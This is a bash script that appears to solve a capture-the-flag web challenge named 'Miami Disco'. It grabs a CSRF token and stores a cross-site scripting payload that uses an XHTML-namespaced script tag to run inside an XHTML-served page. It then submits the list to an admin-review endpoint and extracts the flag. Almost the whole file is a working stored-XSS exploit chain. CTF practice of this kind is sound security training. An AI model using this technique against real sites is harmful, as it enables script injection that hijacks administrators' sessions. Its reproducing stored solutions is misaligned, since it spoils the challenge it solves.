#!/bin/bash
# SPDX-License-Identifier: BSD-3-Clause
PORT=30026

if [[ $1 == "local" ]]; then
  url='http://127.0.0.1:'$PORT
elif [[ $1 == "remote" ]] && [[ -z $2 ]]; then
  url='http://141.85.224.101:'$PORT
elif [[ $# -ne 2 ]]; then
  echo "Usage:"
  echo "$0 {local,remote}"
  echo "or"
  echo "$0 <ip> <port>"
  exit 1
else
  url='http://'$1':'$2
fi

# The list is served as XHTML, where a plain <script> tag is not HTML and
# does not run. Declaring the XHTML namespace on the tag makes it a script.
payload='<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>'

echo "Start exploit for Miami Disco"
cookies=$(mktemp)
trap 'rm -f "$cookies"' EXIT

# Get a CSRF token and a player cookie.
csrf=$(curl -s -c "$cookies" "$url/" |
  grep -o 'name="csrfmiddlewaretoken" value="[^"]*"' |
  cut -d '"' -f 4)

# Store the payload as the newest entry of our list.
curl -s -o /dev/null -b "$cookies" -c "$cookies" "$url/" \
  -H "Referer: $url/" \
  --data-urlencode "csrfmiddlewaretoken=$csrf" \
  --data-urlencode "stored=$payload"

# Ask the admin to open our list.
flag=$(curl -s -b "$cookies" -c "$cookies" "$url/report/" \
  -H "Referer: $url/report/" \
  --data-urlencode "csrfmiddlewaretoken=$csrf" |
  grep -o "SSS{[^}]*}")

echo "Flag is $flag"
echo "----------------------------"
[[ -n $flag ]]
